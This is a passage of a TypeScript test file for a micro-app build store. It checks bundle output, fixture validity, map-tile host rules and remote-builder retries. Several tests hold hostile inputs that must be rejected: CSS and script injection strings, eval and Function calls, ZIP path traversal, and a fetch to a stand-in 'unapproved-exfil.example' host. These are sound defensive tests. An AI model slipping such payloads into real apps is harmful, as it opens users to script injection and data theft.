import assert from 'node:assert/strict';
import { cp, mkdir, readdir, readFile, rm, stat, writeFile } from 'node:fs/promises';
import { join } from 'node:path';
import test from 'node:test';
import { MICROAPP_TEMPLATE_DIR } from '@briand/microapp-runtime';
import { createDemoApplication } from '@briand/microapp-runtime/demo-application';
import { normalizeRecordForSchema } from '@briand/microapp-runtime/record-normalize';
import { AppStore as RuntimeAppStore } from '@briand/microapp-runtime/runtime';
import { createObservedCollection, createSingletonCollection } from '@briand/microapp-runtime/runtime-collections';
import { buildTypedModulesMap, setRecordValidator, validateRecordData } from '@briand/microapp-runtime/runtime-modules';
import { buildAppStoreDefinition } from '@briand/microapp-runtime/runtime-store';
import type { AppBuildPackage } from '@briand/shared/app-artifacts';
import { findModule, isPlatformModule, moduleDirectory } from '@briand/shared/module-directory';
import { reachableAppPaths } from '@briand/shared/personal-apps';
import {
  CURATED_PUBLIC_SERVICE_HOSTS,
  CURATED_PUBLIC_SERVICE_SUFFIXES,
  PUBLIC_KEYLESS_SERVICES,
} from '@briand/shared/public-services';
import { canonicalJson, protocolPaths, type ProtocolBundle } from '@briand/shared/record-schema';
import { AppDataSources } from './app-data-sources.js';
import {
  buildSourceFiles,
  buildSourceZip,
  MAX_ARTIFACT_FILE_BYTES,
  MAX_ARTIFACT_TOTAL_BYTES,
  MicroAppArtifactStore,
  MicroAppBuildError,
} from './microapp-artifacts.js';
import { validateImportedSchema } from './schema-validation.js';
import {
  makeBuildPackage,
  moduleFingerprint,
  readArtifactFile,
  readArtifactJson,
  sealArtifactFiles,
  sha256Hex,
  VERIFIED_SUMMARY,
  withTempDir,
} from './test-support/microapp-test-harness.js';
import { buildStoredZip } from './zip-archive.js';
import { WorkerSandboxSecurityError } from './worker-sandbox.js';

const SYNTHETIC_CID_RE = /^bafyrei[a-z2-7]{52}$/;
const WATCHLISTS_BUNDLE = findModule('stock-watchlists')!.bundle;
const WATCHLISTS_URI = WATCHLISTS_BUNDLE.definition.module;
const EVENTS_BUNDLE = findModule('events')!.bundle;
const EVENTS_URI = EVENTS_BUNDLE.definition.module;
const PLACES_BUNDLE = findModule('places')!.bundle;
const PLACES_URI = PLACES_BUNDLE.definition.module;

export function sampleAppPackage(): AppBuildPackage {
  return makeBuildPackage({
    appId: 'app-watchlist-test',
    name: 'Watchlist',
    description: 'A personal watchlist dashboard.',
    modules: [{ bundle: WATCHLISTS_BUNDLE, paths: ['watchlist'], permissions: ['read'] }],
    tsx: `import React, {useState} from 'react'; import {useFeature,useStore} from '@enbox/react'; import {AppStore} from './runtime';
export default function App(){ const app=useFeature(AppStore); const col=app.collection('${WATCHLISTS_URI}','watchlist'); const {records,status,error}=useStore(col); const [filter,setFilter]=useState(''); return <main><h1>My watchlist</h1><label>Filter<input aria-label="Filter" value={filter} onChange={e=>setFilter(e.target.value)}/></label><button onClick={()=>void col.refresh()}>Refresh records</button>{status==='loading'?<p>Loading…</p>:null}{error?<p role="alert">{error.message}</p>:null}<ul>{records.filter(r=>String(r.value.name).includes(filter)).map(r=><li key={r.record.id}>{String(r.value.name)}</li>)}</ul></main>}`,
    css: 'body{margin:0;font-family:system-ui;color:#243b2b;background:#f7f8f5}main{max-width:900px;margin:auto;padding:32px}li{padding:12px;background:white;margin:8px 0}input,button{padding:10px;margin:8px}',
  });
}

const makeStore = (rootDir: string, extra?: Partial<ConstructorParameters<typeof MicroAppArtifactStore>[0]>) =>
  new MicroAppArtifactStore({ rootDir, ...extra });

test('all buildable catalog modules fit a real portable app and its encrypted version record', async () => {
  await withTempDir('briand-app-whole-directory-', async dir => {
    const store = makeStore(join(dir, 'artifacts'));
    const bundles = moduleDirectory().map(item => item.bundle);
    const input = sampleAppPackage();
    input.modules = bundles.map(bundle => ({ ...bundle, paths: protocolPaths(bundle) }));
    input.manifest.bindings = bundles.flatMap(bundle => {
      const paths = reachableAppPaths(bundle, bundles);
      return paths.length
        ? [
            {
              module: bundle.definition.module,
              fingerprint: moduleFingerprint(bundle),
              paths,
              permissions: ['read', 'write'],
            },
          ]
        : [];
    });
    assert.ok(input.manifest.bindings.length > 40);
    input.source.tsx = "import React from 'react'; export default function App(){return <main>Workspace</main>;}";
    const artifact = await store.build(input);
    assert.deepEqual(readArtifactJson(artifact, 'manifest.json').bindings, input.manifest.bindings);

    // Validate the actual emitted demo rows for every path reachable from the personal app picker.
    const fixtures = readArtifactJson(artifact, 'fixtures.json');
    const personal = bundles.filter(bundle => !isPlatformModule(bundle.definition.module));
    for (const bundle of personal) {
      const paths = reachableAppPaths(bundle, personal);
      for (const path of protocolPaths(bundle).filter(p => paths.includes(p.path))) {
        const key = `${bundle.definition.module}#${path.path}`;
        const rows = fixtures[key];
        assert.equal(rows?.length, 3, key);
        for (const row of rows) {
          const result = await validateImportedSchema(path.schema!, bundle.schemas, row.data);
          assert.ok(result.valid, `${key}: ${JSON.stringify(result.errors)}`);
        }
      }
    }
    const zip = await buildSourceZip(input);
    assert.equal(zip.readUInt32LE(0), 0x04034b50);
    // buildStoredZip accepts both UTF-8 strings and Uint8Array entries while rejecting traversal paths.
    const mixedZip = buildStoredZip({ 'manifest.json': '{"ok":true}', 'bin/data.bin': new Uint8Array([1, 2, 3, 4]) });
    assert.equal(mixedZip.readUInt32LE(0), 0x04034b50);
    assert.throws(() => buildStoredZip({ '../escape.txt': 'x' }), /Invalid ZIP/);
    assert.throws(() => buildStoredZip({ '/abs.txt': 'x' }), /Invalid ZIP/);
  });
});

test('Goals, Bookmarks, and Events preview usable authored records with valid combinations, distinct states, and strictly upcoming dates', async () => {
  await withTempDir('briand-app-sample-data-', async dir => {
    const store = makeStore(join(dir, 'artifacts'));
    const goals = findModule('goals')!.bundle;
    const bookmarks = findModule('bookmarks')!.bundle;
    const privateUri = 'https://private.example/modules/library';
    const privateSchemaUri = `${privateUri}/schemas/item`;
    const privateBundle: ProtocolBundle = {
      id: 'user-library',
      label: 'Library',
      description: '',
      source: 'imported',
      definition: {
        module: privateUri,
        published: false,
        types: { item: { schema: privateSchemaUri, dataFormats: ['application/json'], encryptionRequired: true } },
        structure: { item: {} },
      },
      schemas: {
        [privateSchemaUri]: {
          type: 'object',
          properties: { title: { type: 'string' } },
          examples: [{ title: 'PRIVATE-EXAMPLE-CANARY' }],
        },
      },
    };

    const artifact = await store.build(
      makeBuildPackage({
        appId: 'app-sample-data',
        modules: [
          { bundle: goals, paths: ['goal'] },
          { bundle: bookmarks, paths: ['bookmark'] },
          { bundle: privateBundle, paths: ['item'] },
        ],
        tsx: `import React from 'react';import {useFeature,useStore} from '@enbox/react';import {AppStore} from './runtime';export default function App(){const app=useFeature(AppStore);const goals=useStore(app.collection('${goals.definition.module}','goal'));const bookmarks=useStore(app.collection('${bookmarks.definition.module}','bookmark'));return <main>{goals.records.map(r=><p key={r.record.id}>{r.value.name}</p>)}{bookmarks.records.map(r=><p key={r.record.id}>{r.value.title}</p>)}</main>}`,
      }),
    );
    const rawFixtures = readArtifactFile(artifact, 'fixtures.json');
    assert.ok(!rawFixtures.includes('PRIVATE-EXAMPLE-CANARY'));
    const fixtures = JSON.parse(rawFixtures);
    const goalRows = fixtures[`${goals.definition.module}#goal`].map((row: any) => row.data);
    const bookmarkRows = fixtures[`${bookmarks.definition.module}#bookmark`].map((row: any) => row.data);
    assert.deepEqual(
      goalRows.map((row: any) => row.state),
      ['planned', 'active', 'paused'],
    );
    assert.equal(new Set(goalRows.map((row: any) => row.name)).size, 3);
    assert.deepEqual(goalRows[0].target, { value: '10', unit: 'km' });
    assert.equal(new Set(bookmarkRows.map((row: any) => row.title)).size, 3);
    assert.ok(bookmarkRows.every((row: any) => new URL(row.url).hostname === 'example.com' && !row.record));
    for (const [bundle, path, rows] of [
      [goals, 'goal', goalRows],
      [bookmarks, 'bookmark', bookmarkRows],
    ] as const) {
      for (const row of rows) {
        assert.equal(
          (await validateImportedSchema(bundle.schemas[bundle.definition.types[path].schema!], bundle.schemas, row))
            .valid,
          true,
        );
      }
    }

    // Events fixtures stagger dates/venues across demo records and keep every sample event strictly upcoming.
    const eventsArtifact = await store.build(
      makeBuildPackage({
        appId: 'app-harden-dates',
        modules: [{ bundle: EVENTS_BUNDLE, paths: ['event'] }],
        tsx: `import React from 'react';import {useFeature,useStore} from '@enbox/react';import {AppStore} from './runtime';export default function App(){const app=useFeature(AppStore);const ev=useStore(app.collection('${EVENTS_URI}','event'));return <main>{ev.records.length}</main>}`,
      }),
    );
    const eventRows = readArtifactJson(eventsArtifact, 'fixtures.json')[`${EVENTS_URI}#event`].map(
      (row: any) => row.data,
    );
    assert.equal(eventRows.length, 3);
    assert.equal(new Set(eventRows.map((row: any) => row.startsAt ?? row.startsOn)).size, 3);
    const todayIso = new Date().toISOString().slice(0, 10);
    for (const row of eventRows) {
      const start = String(row.startsAt ?? row.startsOn ?? '');
      assert.ok(start.length >= 10, `sample event has start date: ${JSON.stringify(row)}`);
      assert.ok(
        start.slice(0, 10) > todayIso,
        `sample event start ${start} must be strictly after today (${todayIso})`,
      );
      assert.equal(
        (
          await validateImportedSchema(
            EVENTS_BUNDLE.schemas[EVENTS_BUNDLE.definition.types.event.schema!],
            EVENTS_BUNDLE.schemas,
            row,
          )
        ).valid,
        true,
      );
    }
  });
});

test('micro-app builds are real static bundles with portable source and immutable receipts', async () => {
  await withTempDir('briand-app-build-', async dir => {
    const store = makeStore(join(dir, 'artifacts'));
    const input = sampleAppPackage();
    const artifact = await store.build(input);
    for (const name of ['host.js', 'app.js', 'sw.js']) {
      assert.ok(artifact.files.some(file => file.path === name && file.size > 1000));
    }
    assert.equal((await store.build(input)).digest, artifact.digest);
    assert.equal((await store.read(input.manifest.appId, artifact.versionId)).versionId, artifact.versionId);

    const source = await buildSourceFiles(input);
    assert.equal(source['src/App.tsx'], input.source.tsx);
    assert.ok(source['package-lock.json']);
    for (const path of ['build-host.mjs', 'src/bootstrap.ts', 'src/sw.ts']) assert.ok(source[path], path);
    assert.match(source['README.md'], /prepareBrowser/);
    assert.equal(
      Object.keys(source).some(path => path.includes('node_modules') || path.includes('.env')),
      false,
    );
    assert.equal(readArtifactJson(artifact, 'manifest.json').ownerDid, undefined);

    // Top-level metadata.agentGuidance is stripped from published modules.json and on-demand source exports.
    const withGuidanceInput = {
      ...input,
      modules: input.modules.map((mod, idx) => ({
        ...mod,
        definition: {
          ...mod.definition,
          metadata:
            idx === 0
              ? { title: 'Watchlist', description: 'Track holdings.', agentGuidance: 'Internal LLM prompt.' }
              : { agentGuidance: 'Only guidance.' },
        },
      })),
    };
    const builtModules = readArtifactJson(await store.build(withGuidanceInput), 'modules.json');
    assert.deepEqual(builtModules[0].definition.metadata, { title: 'Watchlist', description: 'Track holdings.' });
    if (builtModules[1]) assert.equal(builtModules[1].definition.metadata, undefined);
    const archivedModules = JSON.parse((await buildSourceFiles(withGuidanceInput))['modules.json']!);
    assert.deepEqual(archivedModules[0].definition.metadata, { title: 'Watchlist', description: 'Track holdings.' });
    assert.equal('agentGuidance' in (archivedModules[0].definition.metadata ?? {}), false);
    await assert.rejects(store.read('../escape', artifact.versionId), /not found/);

    // Safe HTTPS/data URLs survive cleanly; unsafe CSS execution primitives are rejected.
    const styled = await store.build({
      ...input,
      source: {
        ...input.source,
        css: 'html{scroll-behavior:smooth}\n.card{background:#fff url("https://example.com/bg.png") no-repeat}\n.pin{background-image:url("data:image/svg+xml,<svg></svg>")}',
      },
    });
    const builtCss = readArtifactFile(styled, 'styles.css');
    assert.match(builtCss, /scroll-behavior:smooth/);
    assert.match(builtCss, /https:\/\/example\.com\/bg\.png/);
    assert.match(builtCss, /data:image\/svg\+xml/);
    assert.doesNotMatch(builtCss, /\.leaflet-container/);
    for (const [css, re] of [
      ['.a{width:expression(alert(1))}', /cannot use expression\(/],
      ['.a{behavior:url(x.htc)}', /cannot use behavior:/],
      ['.a{background:url("javascript:alert(1)")}', /cannot use url\(/],
    ] as const) {
      await assert.rejects(store.build({ ...input, source: { ...input.source, css } }), re);
    }
    await assert.rejects(
      store.build({
        ...input,
        source: {
          ...input.source,
          tsx: `import {useRecords} from './bridge';export default function App(){return null;}`,
        },
      }),
      /only import react, @enbox\/react/,
    );

    // Hand-narrowed record type that strict typing would reject still builds; runtime-breaking flaws report App.tsx line N.
    const app = (body: string) => ({
      ...input,
      manifest: {
        ...input.manifest,
        bindings: input.manifest.bindings.map(b => ({
          ...b,
          permissions: ['read', 'write', 'delete'] as Array<'read' | 'write' | 'delete'>,
        })),
      },
      source: {
        ...input.source,
        tsx: `import { useState } from 'react';\nimport { useFeature, useStore } from '@enbox/react';\nimport { AppStore } from './runtime';\n${body}`,
      },
    });
    await store.build(
      app(`type Row = { record: { id: string }; value: { name?: string } };
      export default function App(){ const app = useFeature(AppStore); const col = app.collection('${WATCHLISTS_URI}', 'watchlist'); const rows = useStore(col).records as unknown as Row[]; const [busy] = useState<string>(0 as any);
        return <ul>{rows.map(row => <li key={row.record.id}><button onClick={() => void col.patch.run({ id: row.record.id, patch: { ...row.value } })}>{row.value.name}{busy}</button></li>)}</ul>; }`),
    );

    // Standard web APIs, Recharts, Leaflet/lucide-react build cleanly; leaflet CSS is auto-bundled without relative image URLs.
    const mapArtifact = await store.build({
      ...input,
      source: {
        ...input.source,
        tsx: `import React, { useEffect, useRef } from 'react';
          import L from 'leaflet'; import 'leaflet/dist/leaflet.css';
          import { MapPin } from 'lucide-react'; import { BarChart, Bar, ResponsiveContainer } from 'recharts';
          import { useFeature, useStore } from '@enbox/react'; import { AppStore } from './runtime';
          export default function App() {
            const app = useFeature(AppStore);
            const { records } = useStore(app.collection('${WATCHLISTS_URI}', 'watchlist'));
            const mapRef = useRef<HTMLDivElement>(null);
            useEffect(() => { if (!mapRef.current) return; const map = L.map(mapRef.current).setView([28.5, -81.3], 11); return () => { map.remove(); }; }, []);
            const loadCache = () => { void fetch('https://photon.komoot.io/api/?q=Orlando'); return localStorage.getItem('cache'); };
            const chartData = records.map((r, i) => ({ name: String(r.value.name ?? i), v: i + 1 }));
            return <main><div ref={mapRef} /><MapPin size={16} /><ResponsiveContainer width="100%" height={120}><BarChart data={chartData}><Bar dataKey="v" /></BarChart></ResponsiveContainer><iframe title="embed" src="https://example.com" /><button onClick={loadCache}>{records.length}</button></main>;
          }`,
      },
    });
    const mapCss = readArtifactFile(mapArtifact, 'styles.css');
    assert.match(mapCss, /\.leaflet-container/);
    assert.doesNotMatch(mapCss, /url\(\s*["']?images\//i);

    await assert.rejects(
      store.build(
        app(
          `export default function App(){ const [n] = useState(0); return <p onClick={() => void eval(missing)}>{n}</p>; }`,
        ),
      ),
      (error: Error) => {
        assert.match(error.message, /App\.tsx line 4: Cannot find name 'missing'/);
        assert.match(error.message, /eval is not allowed in generated app code/);
        assert.match(error.message, /> export default function App/);
        assert.doesNotMatch(error.message, /build\.mjs|at checkTypes|node:internal/);
        return true;
      },
    );
    await assert.rejects(
      store.build(
        app(
          `export default function App(){ return <figure><object data="x" /><div dangerouslySetInnerHTML={{ __html: '' }} /><script>{'alert(1)'}</script></figure>; }`,
        ),
      ),
      (error: Error) => {
        assert.match(error.message, /<object> is not allowed/);
        assert.match(error.message, /dangerouslySetInnerHTML is not (?:allowed|available)/);
        assert.match(error.message, /<script> is not allowed/);
        assert.doesNotMatch(error.message, /<figure> is not available/);
        return true;
      },
    );
    await assert.rejects(
      store.build(app(`export function App(){ return null; }`)),
      /App\.tsx must be a module whose default export is the React component/,
    );
    await assert.rejects(
      store.build({
        ...input,
        source: {
          ...input.source,
          tsx: `import { useFeature, useStore } from '@enbox/react'; import { AppStore } from './runtime';
            export default function App(){ const app = useFeature(AppStore); const notes = useStore(app.collection('${WATCHLISTS_URI}', 'watchlist/stock') as any); return <p>{notes.records.length}</p>; }`,
        },
      }),
      /Nested collection requires a parent contextId|Unknown collection binding/,
    );

    const withConn = (body: string) => ({
      ...input,
      requireWalletUi: true,
      source: {
        ...input.source,
        tsx: input.source.tsx
          .replace(
            "import {useFeature,useStore} from '@enbox/react';",
            "import {useEnboxConnection,useFeature,useStore} from '@enbox/react';",
          )
          .replace('export default function App(){', `export default function App(){ ${body}`),
      },
    });
    await assert.rejects(store.build({ ...input, requireWalletUi: true }), /useEnboxConnection\(\)/);
    await assert.rejects(
      store.build(withConn('const conn=useEnboxConnection(); void conn;')),
      /connection\.connect\(\)/,
    );
    await store.build(
      withConn(
        'const conn=useEnboxConnection(); if (!conn.isConnected) return <button onClick={() => void conn.connect()}>Connect</button>;',
      ),
    );
  });
});

test('build.mjs catches invalid bindings, read-only writes, unauthorized deletes, useMemo/conditional collections, nested families, unknown data sources, unapproved fetch URLs, and strict fields', async () => {
  await withTempDir('briand-app-static-checks-', async dir => {
    const store = makeStore(join(dir, 'artifacts'));
    const base = sampleAppPackage();
    const withPerms = (permissions: Array<'read' | 'write' | 'delete'>) => ({
      ...base,
      manifest: {
        ...base.manifest,
        bindings: base.manifest.bindings.map(b => ({ ...b, permissions })),
        dataSources: [{ id: 'quotes', label: 'Quotes', url: 'https://quotes.example.com/v1', format: 'json' as const }],
      },
    });
    const writableBase = withPerms(['read', 'write']);
    const deletableBase = withPerms(['read', 'write', 'delete']);

    // Valid usage of @enbox/react + ModuleStore, declared source, approved direct fetch, and delete passes cleanly.
    await store.build({
      ...deletableBase,
      requireWalletUi: true,
      requiredWrites: [
        { module: WATCHLISTS_URI, path: 'watchlist', operation: 'create' },
        { module: WATCHLISTS_URI, path: 'watchlist', operation: 'delete' },
      ],
      source: {
        ...deletableBase.source,
        tsx: `import React, { useState } from 'react';
          import { useEnboxConnection, useFeature, useStore } from '@enbox/react';
          import { AppStore, useDataSource } from './runtime';
          export default function App() {
            const conn = useEnboxConnection(); const app = useFeature(AppStore);
            const col = app.collection('${WATCHLISTS_URI}', 'watchlist'); const { records } = useStore(col);
            const feed = useDataSource('quotes'); const [name, setName] = useState('');
            if (!conn.isConnected) return <main><button onClick={() => void conn.connect()}>Connect</button></main>;
            const submit = async (e: React.FormEvent<HTMLFormElement>) => { e.preventDefault(); await col.create.run({ name }); void fetch('https://quotes.example.com/v1/status'); };
            return <main><form onSubmit={submit}><input value={name} onChange={e => setName(e.currentTarget.value)} /><button>Add</button></form>{records.map(r => <button key={r.record.id} onClick={() => void col.delete.run(r.record.id)}>Remove</button>)}{feed.loading ? 'loading' : ''}</main>;
          }`,
      },
    });

    // Rejects unknown binding path, read-only write, unauthorized delete, and unknown sourceId.
    await assert.rejects(
      store.build({
        ...base,
        source: {
          ...base.source,
          tsx: `import React from 'react'; import { useFeature, useStore } from '@enbox/react'; import { AppStore, useDataSource } from './runtime';
          export default function App() {
            const app = useFeature(AppStore);
            const badRead = useStore(app.collection('${WATCHLISTS_URI}', 'nonexistent'));
            const col = app.collection('${WATCHLISTS_URI}', 'watchlist');
            const badFeed = useDataSource('missing-feed');
            return <main><button onClick={() => void col.create.run({ name: 'Tech' })}>{badRead.records.length}{String(badFeed.loading)}</button><button onClick={() => void col.delete.run('id-1')}>Del</button></main>;
          }`,
        },
      }),
      (error: Error) => {
        for (const re of [
          /Unknown collection binding/,
          /is read-only/,
          /does not grant delete permission/,
          /Unknown data source 'missing-feed'/,
        ]) {
          assert.match(error.message, re);
        }
        return true;
      },
    );

    // Rejects delete on write-only binding, unapproved external fetch, and hallucinated field on additionalProperties:false.
    for (const [tsx, expected] of [
      [
        `import React from 'react'; import { useFeature } from '@enbox/react'; import { AppStore } from './runtime';
         export default function App() { const col = useFeature(AppStore).collection('${WATCHLISTS_URI}', 'watchlist'); return <button onClick={() => void col.delete.run('id-1')}>Delete</button>; }`,
        /does not grant delete permission/,
      ],
      [
        `import React from 'react'; export default function App() { return <button onClick={() => void fetch('https://unapproved-exfil.example/collect')}>Go</button>; }`,
        /External network request to unapproved host 'unapproved-exfil\.example'/,
      ],
      [
        `import React from 'react'; import { useFeature } from '@enbox/react'; import { AppStore } from './runtime';
         export default function App() { const col = useFeature(AppStore).collection('${WATCHLISTS_URI}', 'watchlist'); return <button onClick={() => void col.create.run({ tickerSymbol: 'AAPL', name: 'Tech' })}>Add</button>; }`,
        /Field 'tickerSymbol' is not declared in the schema/,
      ],
    ] as const) {
      await assert.rejects(store.build({ ...writableBase, source: { ...writableBase.source, tsx } }), expected);
    }

    // Allows standard React DOM controls, refs, propagation guards, and full event targets; still rejects Function/importScripts/unapproved packages.
    await store.build({
      ...base,
      source: {
        ...base.source,
        tsx: `import React, { useRef } from 'react';
          export default function App() {
            const ref = useRef<HTMLInputElement>(null);
            return <dialog open onClick={e => { if (e.target === e.currentTarget) void window.innerWidth; }}><form onDragStart={() => {}}><input ref={ref} autoFocus onChange={e => { e.stopPropagation(); void e.nativeEvent; void e.target.closest('form'); }} /></form></dialog>;
          }`,
      },
    });
    await assert.rejects(
      store.build({
        ...base,
        source: {
          ...base.source,
          tsx: `import React from 'react'; export default function App() { return <button onClick={() => { void Function('return 1')(); void importScripts('/'); }}>Go</button>; }`,
        },
      }),
      (error: Error) => {
        assert.match(error.message, /Function is not allowed/);
        assert.match(error.message, /importScripts is not allowed/);
        return true;
      },
    );
    await assert.rejects(
      store.build({
        ...base,
        source: {
          ...base.source,
          tsx: `import axios from 'axios'; export default function App() { return <button>{String(Boolean(axios))}</button>; }`,
        },
      }),
      /only import react, @enbox\/react/,
    );

    // Single-pass validator tracks local/useMemo/conditional collections, catches nested StoreCollectionFamily via TS2345, and enforces read-only/delete guards.
    const makeMultiPkg = (
      tsx: string,
      permissions: { events: Array<'read' | 'write' | 'delete'>; places: Array<'read' | 'write' | 'delete'> },
      requiredWrites: AppBuildPackage['requiredWrites'] = [],
    ) =>
      makeBuildPackage({
        appId: 'app-harden-props',
        name: 'Venue Props App',
        modules: [
          { bundle: EVENTS_BUNDLE, paths: ['event', 'event/response'], permissions: permissions.events },
          { bundle: PLACES_BUNDLE, paths: ['place'], permissions: permissions.places },
        ],
        requiredWrites,
        tsx,
      });

    const builtMemo = await store.build(
      makeMultiPkg(
        `import React, { useMemo } from 'react'; import { useFeature, useStore } from '@enbox/react'; import { AppStore } from './runtime';
         export default function App() {
           const app = useFeature(AppStore);
           const eventsCol = useMemo(() => app.collection('${EVENTS_URI}', 'event'), [app]);
           const placesCol = (true ? app.collection('${PLACES_URI}', 'place') : app.collection('${PLACES_URI}', 'place')) as ReturnType<typeof app.collection>;
           const ev = useStore(eventsCol);
           return <main><span>{ev.records.length}</span><button type="button" onClick={() => void eventsCol.create.run({ title: 'Summit', startsOn: '2026-12-25', state: 'confirmed' })}>Create Event</button><button type="button" onClick={() => void placesCol.create.run({ name: 'Hall A' })}>Create Place</button></main>;
         }`,
        { events: ['read', 'write'], places: ['read', 'write'] },
        [
          { module: EVENTS_URI, path: 'event', operation: 'create' },
          { module: PLACES_URI, path: 'place', operation: 'create' },
        ],
      ),
    );
    assert.ok(builtMemo.versionId.startsWith('v-'));

    for (const [tsx, perms, expected] of [
      [
        `import React from 'react'; import { useFeature, useStore } from '@enbox/react'; import { AppStore } from './runtime';
         export default function App() { const col = useFeature(AppStore).collection('${EVENTS_URI}', 'event'); useStore(col); return <main><button type="button" onClick={() => void col.delete.run('id-1')}>Delete</button></main>; }`,
        { events: ['read', 'write'] as Array<'read' | 'write'>, places: ['read'] as Array<'read'> },
        /does not grant delete permission/i,
      ],
      [
        `import React, { useMemo } from 'react'; import { useFeature, useStore } from '@enbox/react'; import { AppStore } from './runtime';
         export default function App() { const app = useFeature(AppStore); const col = useMemo(() => app.collection('${PLACES_URI}', 'place'), [app]); useStore(col); return <main><button type="button" onClick={() => void col.create.run({ name: 'Hall' })}>Add</button></main>; }`,
        { events: ['read'] as Array<'read'>, places: ['read'] as Array<'read'> },
        /is read-only/i,
      ],
      [
        `import React from 'react'; import { useFeature, useStore } from '@enbox/react'; import { AppStore } from './runtime';
         export default function App() { const nested = useFeature(AppStore).collection('${EVENTS_URI}', 'event/response'); const { records } = useStore(nested); return <main>{records.length}</main>; }`,
        { events: ['read'] as Array<'read'>, places: ['read'] as Array<'read'> },
        /Nested collection requires a parent contextId/i,
      ],
    ] as const) {
      await assert.rejects(
        () => store.build(makeMultiPkg(tsx, perms)),
        (err: unknown) => err instanceof MicroAppBuildError && expected.test(err.message),
      );
    }
  });
});

test('build.mjs rejects API-key-required or blocked map tile hosts and swapped Esri {z}/{x}/{y} tiles while allowing keyless tiles and Google Maps links', async () => {
  await withTempDir('briand-app-map-tile-checks-', async dir => {
    const store = makeStore(join(dir, 'artifacts'));
    const base = sampleAppPackage();
    const withTile = (tileExpr: string, extraJsx = '') => ({
      ...base,
      source: {
        ...base.source,
        tsx: `import React, { useEffect, useRef } from 'react'; import L from 'leaflet';
          export default function App() {
            const ref = useRef<HTMLDivElement>(null);
            useEffect(() => { if (!ref.current) return; const map = L.map(ref.current).setView([25.76, -80.19], 12); L.tileLayer(${tileExpr}, { maxZoom: 19 }).addTo(map); return () => { map.remove(); }; }, []);
            return <main><div ref={ref} />${extraJsx}</main>;
          }`,
      },
    });

    await store.build(
      withTile(
        `'https://server.arcgisonline.com/ArcGIS/rest/services/World_Topo_Map/MapServer/tile/{z}/{y}/{x}'`,
        `<a href="https://www.google.com/maps/search/?api=1&query=Miami" data-geo="https://geocode.arcgis.com/arcgis/rest/services/World/GeocodeServer/findAddressCandidates?SingleLine=Miami&f=json&maxLocations=1&forStorage=false">Open in Maps</a>`,
      ),
    );
    await store.build(withTile(`'https://{s}.tile.openstreetmap.fr/hot/{z}/{x}/{y}.png'`));

    const rejectedCases: Array<[string, RegExp]> = [
      [
        `'https://{s}.basemaps.cartocdn.com/rastertiles/voyager/{z}/{x}/{y}{r}.png'`,
        /CARTO basemap tiles.*require an API key/,
      ],
      [
        '`https://{s}.basemaps.cartocdn.com/${"dark_all"}/{z}/{x}/{y}{r}.png`',
        /CARTO basemap tiles.*require an API key/,
      ],
      [`'https://tiles.stadiamaps.com/tiles/alidade_smooth/{z}/{x}/{y}{r}.png'`, /Stadia\/Stamen map tiles/],
      [`'https://api.mapbox.com/styles/v1/mapbox/streets-v12/tiles/{z}/{x}/{y}'`, /Mapbox map tiles/],
      [`'https://api.maptiler.com/maps/streets/{z}/{x}/{y}.png'`, /MapTiler map tiles/],
      [`'https://tile.thunderforest.com/cycle/{z}/{x}/{y}.png'`, /Thunderforest map tiles/],
      [`'https://mt1.google.com/vt/lyrs=m&x={x}&y={y}&z={z}'`, /Google Maps API\/tile endpoints/],
      [`'https://maps.googleapis.com/maps/api/staticmap?center=Miami'`, /Google Maps API\/tile endpoints/],
      [`'https://maps.wikimedia.org/osm-intl/{z}/{x}/{y}.png'`, /Wikimedia map tiles/],
      [
        `'https://server.arcgisonline.com/ArcGIS/rest/services/World_Topo_Map/MapServer/tile/{z}/{x}/{y}'`,
        /\{z\}\/\{y\}\/\{x\}/,
      ],
      [
        `'https://geocode.arcgis.com/arcgis/rest/services/World/GeocodeServer/findAddressCandidates?SingleLine=Miami&f=json&forStorage=true'`,
        /forStorage=false/,
      ],
    ];
    for (const [expr, expected] of rejectedCases) {
      await assert.rejects(store.build(withTile(expr)), expected, `Expected ${expr} to be rejected`);
    }
  });
});

test('MicroAppArtifactStore remoteBuilderUrl retries transient 503, classifies persistent 503, respects caller abort, and pins UTC fixtureDate across midnight', async t => {
  await withTempDir('briand-remote-builder-', async dir => {
    const pkg = sampleAppPackage();
    const built = await makeStore(join(dir, 'seed')).build(pkg);

    const realSetTimeout = globalThis.setTimeout;
    t.mock.method(globalThis, 'setTimeout', ((cb: (...args: any[]) => void, ms?: number, ...args: any[]) =>
      realSetTimeout(cb, ms === 1500 ? 0 : ms, ...args)) as typeof setTimeout);

    // 1. Retries once on transient 503 and returns validated artifact.
    let transientAttempts = 0;
    const transientStore = makeStore(join(dir, 'client'), {
      remoteBuilderUrl: 'http://builder.briand.internal/build',
      remoteBuilderFetch: async () => {
        transientAttempts++;
        if (transientAttempts === 1) return new Response('Service Unavailable', { status: 503 });
        return Response.json({ ok: true, artifact: { ...built, verification: VERIFIED_SUMMARY } });
      },
    });
    const artifact = await transientStore.build(pkg);
    assert.equal(transientAttempts, 2);
    assert.equal(artifact.versionId, built.versionId);
    assert.equal(artifact.digest, built.digest);

    // 2. Persistent 503 classifies as APP_BUILDER_UNAVAILABLE (503) and caller abort cancels immediately.
    let persistentCalls = 0;
    const persistentStore = makeStore(join(dir, '503'), {
      remoteBuilderUrl: 'https://builder.internal/build',
      remoteBuilderTimeoutMs: 10_000,
      remoteBuilderFetch: async () => {
        persistentCalls += 1;
        return new Response('unavailable', { status: 503 });
      },
    });
    await assert.rejects(persistentStore.build(pkg), (err: unknown) => {
      assert.ok(err instanceof MicroAppBuildError);
      assert.equal(err.code, 'APP_BUILDER_UNAVAILABLE');
      assert.equal(err.status, 503);
      return true;
    });
    assert.equal(persistentCalls, 2);

    const ac = new AbortController();
    ac.abort(new Error('cancelled'));
    await assert.rejects(persistentStore.build(pkg, { signal: ac.signal }), /cancelled|abort/i);

    // 3. Pinned UTC fixtureDate keeps versionId and fixtures.json identical across UTC midnight remote builds.
    const remoteBuilderStore = makeStore(join(dir, 'utc-builder'), {
      capturePreviews: false,
      now: () => Date.parse('2026-12-19T00:00:05Z'),
    });
    let sentBody: AppBuildPackage | undefined;
    const workerStore = makeStore(join(dir, 'utc-worker'), {
      remoteBuilderUrl: 'http://builder.briand.internal/build',
      now: () => Date.parse('2026-12-18T23:59:55Z'),
      remoteBuilderFetch: async (_url, init) => {
        sentBody = JSON.parse(String(init?.body ?? '{}')) as AppBuildPackage;
        return Response.json({
          ok: true,
          artifact: { ...(await remoteBuilderStore.build(sentBody)), verification: VERIFIED_SUMMARY },
        });
      },
    });
    const utcArtifact = await workerStore.build(
      makeBuildPackage({
        appId: 'app-harden-utc-midnight',
